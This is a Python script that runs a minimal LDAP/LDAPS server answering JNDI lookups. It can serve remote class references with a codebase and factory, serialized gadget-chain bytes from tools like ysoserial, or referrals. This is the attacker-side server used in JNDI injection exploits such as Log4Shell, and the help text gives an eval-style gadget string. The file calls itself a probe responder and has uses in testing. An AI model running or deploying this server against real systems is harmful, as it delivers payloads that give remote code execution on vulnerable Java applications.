#!/usr/bin/env python3
"""Minimal standalone LDAP / LDAPS JNDI probe responder (zero external dependencies).

Supports responding to JNDI LDAPv3 Bind + SearchRequest queries with:
  1. `reference`  — javaClassName + javaFactory + javaReferenceAddress entries
  2. `serialized` — javaClassName + javaSerializedData (raw bytes from ysoserial / java-chains)
  3. `referral`   — SearchResultReference pointing to an alternate URL

Logs every peer connection, Bind, and SearchRequest baseDN to stdout for clean
class-resolution / reachability / protocol verification without hand-coding BER.
"""

from __future__ import annotations

import argparse
import os
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from typing import List, Tuple


def ber_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def ber_tlv(tag: int, val: bytes) -> bytes:
    return bytes([tag]) + ber_len(len(val)) + val


def ber_int(v: int) -> bytes:
    if v == 0:
        return ber_tlv(0x02, b"\x00")
    out = []
    tmp = v
    while tmp > 0:
        out.append(tmp & 0xFF)
        tmp >>= 8
    out.reverse()
    if out[0] & 0x80:
        out.insert(0, 0)
    return ber_tlv(0x02, bytes(out))


def ber_str(s: str | bytes, tag: int = 0x04) -> bytes:
    raw = s.encode("utf-8") if isinstance(s, str) else s
    return ber_tlv(tag, raw)


def ber_seq(items: List[bytes], tag: int = 0x30) -> bytes:
    return ber_tlv(tag, b"".join(items))


def read_ber_len(buf: bytes, pos: int) -> Tuple[int, int]:
    first = buf[pos]
    pos += 1
    if first < 0x80:
        return first, pos
    count = first & 0x7F
    val = int.from_bytes(buf[pos : pos + count], "big")
    return val, pos + count


def parse_ldap_packet(buf: bytes) -> Tuple[int, int, bytes, int] | None:
    if len(buf) < 2 or buf[0] != 0x30:
        return None
    try:
        msg_len, p = read_ber_len(buf, 1)
    except IndexError:
        return None
    total = p + msg_len
    if len(buf) < total:
        return None
    if buf[p] != 0x02:
        return None
    id_len, p2 = read_ber_len(buf, p + 1)
    msg_id = int.from_bytes(buf[p2 : p2 + id_len], "big")
    op_pos = p2 + id_len
    op_tag = buf[op_pos]
    op_len, op_val_pos = read_ber_len(buf, op_pos + 1)
    return msg_id, op_tag, buf[op_val_pos : op_val_pos + op_len], total


def parse_search_base(op_body: bytes) -> str:
    if not op_body or op_body[0] != 0x04:
        return ""
    dn_len, p = read_ber_len(op_body, 1)
    return op_body[p : p + dn_len].decode("utf-8", errors="replace")


def ldap_msg(msg_id: int, op_tag: int, body: bytes) -> bytes:
    return ber_seq([ber_int(msg_id), ber_tlv(op_tag, body)])


def bind_ok(msg_id: int) -> bytes:
    return ldap_msg(msg_id, 0x61, ber_tlv(0x0A, b"\x00") + ber_str("") + ber_str(""))


def search_done(msg_id: int) -> bytes:
    return ldap_msg(msg_id, 0x65, ber_tlv(0x0A, b"\x00") + ber_str("") + ber_str(""))


def partial_attr(name: str, values: List[bytes | str]) -> bytes:
    vals = ber_seq([ber_str(v) for v in values], tag=0x31)
    return ber_seq([ber_str(name), vals])


def build_entry_response(
    msg_id: int,
    dn: str,
    mode: str,
    class_name: str,
    factory: str,
    codebase: str,
    ref_addrs: List[str],
    serialized_bytes: bytes,
    referral_url: str,
) -> List[bytes]:
    if mode == "referral":
        ref = ldap_msg(msg_id, 0x73, ber_str(referral_url))
        return [ref, search_done(msg_id)]

    attrs: List[bytes] = [partial_attr("javaClassName", [class_name])]
    if mode == "serialized":
        attrs.append(partial_attr("javaSerializedData", [serialized_bytes]))
    else:
        if factory:
            attrs.append(partial_attr("javaFactory", [factory]))
        if codebase:
            attrs.append(partial_attr("javaCodeBase", [codebase]))
        if ref_addrs:
            attrs.append(partial_attr("javaReferenceAddress", ref_addrs))

    entry = ldap_msg(msg_id, 0x64, ber_str(dn) + ber_seq(attrs))
    return [entry, search_done(msg_id)]


def generate_self_signed_cert(tmp_dir: Path) -> Tuple[str, str]:
    cert = tmp_dir / "cert.pem"
    key = tmp_dir / "key.pem"
    subprocess.run(
        [
            "openssl",
            "req",
            "-x509",
            "-newkey",
            "rsa:2048",
            "-nodes",
            "-keyout",
            str(key),
            "-out",
            str(cert),
            "-days",
            "1",
            "-subj",
            "/CN=localhost",
        ],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    return str(cert), str(key)


def handle_client(conn: socket.socket, addr: Tuple[str, int], args: argparse.Namespace, serialized_bytes: bytes) -> None:
    peer = f"{addr[0]}:{addr[1]}"
    buf = b""
    try:
        conn.settimeout(10.0)
        while True:
            chunk = conn.recv(8192)
            if not chunk:
                break
            buf += chunk
            while True:
                parsed = parse_ldap_packet(buf)
                if not parsed:
                    break
                msg_id, op_tag, op_body, consumed = parsed
                buf = buf[consumed:]
                if op_tag == 0x60:  # BindRequest
                    print(f"[BIND] peer={peer} msgId={msg_id}", flush=True)
                    conn.sendall(bind_ok(msg_id))
                elif op_tag == 0x63:  # SearchRequest
                    base_dn = parse_search_base(op_body)
                    print(f"[SEARCH] peer={peer} msgId={msg_id} baseDN={base_dn!r} mode={args.mode}", flush=True)
                    dn = base_dn or "cn=obj"
                    for pkt in build_entry_response(
                        msg_id=msg_id,
                        dn=dn,
                        mode=args.mode,
                        class_name=args.class_name,
                        factory=args.factory,
                        codebase=args.codebase,
                        ref_addrs=args.ref_addr or [],
                        serialized_bytes=serialized_bytes,
                        referral_url=args.referral_url,
                    ):
                        conn.sendall(pkt)
                elif op_tag == 0x42:  # UnbindRequest
                    print(f"[UNBIND] peer={peer}", flush=True)
                    return
                else:
                    print(f"[OP 0x{op_tag:02x}] peer={peer} msgId={msg_id}", flush=True)
    except Exception as exc:
        print(f"[CONN_ERR] peer={peer} {type(exc).__name__}: {exc}", flush=True)
    finally:
        try:
            conn.close()
        except OSError:
            pass


def main() -> int:
    ap = argparse.ArgumentParser(description="Standalone LDAP/LDAPS JNDI test responder")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=1389)
    ap.add_argument("--tls", action="store_true", help="Enable LDAPS with ephemeral self-signed cert")
    ap.add_argument("--mode", choices=["reference", "serialized", "referral"], default="reference")
    ap.add_argument("--class-name", default="javax.naming.Reference")
    ap.add_argument("--factory", default="")
    ap.add_argument("--codebase", default="")
    ap.add_argument(
        "--ref-addr",
        action="append",
        help="javaReferenceAddress item, e.g. '#0#forceString#x=eval' (repeatable)",
    )
    ap.add_argument("--serialized-file", default="", help="Path to serialized bytes (for --mode serialized)")
    ap.add_argument("--referral-url", default="", help="Target URL (for --mode referral)")
    ap.add_argument("--duration", type=int, default=0, help="Auto-exit after N seconds (0=forever)")
    args = ap.parse_args()

    serialized_bytes = b""
    if args.mode == "serialized":
        if not args.serialized_file:
            ap.error("--serialized-file is required when --mode serialized")
        serialized_bytes = Path(args.serialized_file).read_bytes()
    elif args.mode == "referral" and not args.referral_url:
        ap.error("--referral-url is required when --mode referral")

    tmp_dir_ctx = tempfile.TemporaryDirectory(prefix="jndi-tls-")
    ssl_ctx = None
    if args.tls:
        cert, key = generate_self_signed_cert(Path(tmp_dir_ctx.name))
        ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ssl_ctx.load_cert_chain(certfile=cert, keyfile=key)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.host, args.port))
    srv.listen(32)
    srv.settimeout(1.0)

    scheme = "ldaps" if args.tls else "ldap"
    print(f"[LISTEN] {scheme}://{args.host}:{args.port} mode={args.mode} class={args.class_name}", flush=True)
    deadline = time.time() + args.duration if args.duration > 0 else 0.0
    try:
        while True:
            if deadline and time.time() >= deadline:
                break
            try:
                raw_conn, addr = srv.accept()
            except socket.timeout:
                continue
            if ssl_ctx:
                try:
                    conn = ssl_ctx.wrap_socket(raw_conn, server_side=True)
                except Exception as exc:
                    print(f"[TLS_ERR] peer={addr[0]}:{addr[1]} {exc}", flush=True)
                    raw_conn.close()
                    continue
            else:
                conn = raw_conn
            threading.Thread(target=handle_client, args=(conn, addr, args, serialized_bytes), daemon=True).start()
    finally:
        srv.close()
        tmp_dir_ctx.cleanup()
    return 0


if __name__ == "__main__":
    sys.exit(main())
